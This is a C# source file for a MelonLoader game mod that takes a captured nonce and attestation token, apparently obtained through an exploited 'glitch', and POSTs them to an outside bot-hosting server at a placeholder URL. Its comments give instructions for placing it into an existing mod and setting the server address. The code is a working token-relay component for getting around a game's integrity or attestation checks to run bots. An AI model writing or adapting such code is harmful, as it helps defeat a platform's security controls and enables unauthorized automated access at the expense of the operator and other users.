using System;
using System.Net.Http;
using System.Text;
using System.Threading.Tasks;
using MelonLoader;

// drop into the existing Melon mod that already sees the nonce + attest
// call UploadPair(nonce, attest) the moment both are available from the glitch

public class TokenUploader
{
    private static readonly HttpClient client = new HttpClient();
    // set this to the public URL of the bot-hosting deployment + /upload
    // example: http://your-deployment.bot-hosting.net:8080/upload
    private const string UPLOAD_URL = "http://YOUR_BOT_HOST:8080/upload";

    public static void UploadPair(string nonce, string attest)
    {
        Task.Run(async () =>
        {
            try
            {
                var payload = $"{{\"nonce\":\"{nonce}\",\"attest\":\"{attest}\"}}";
                var content = new StringContent(payload, Encoding.UTF8, "application/json");
                var resp = await client.PostAsync(UPLOAD_URL, content);
                MelonLogger.Msg($"uploaded pair: {resp.StatusCode}");
            }
            catch (Exception e)
            {
                MelonLogger.Error($"upload failed: {e.Message}");
            }
        });
    }
}
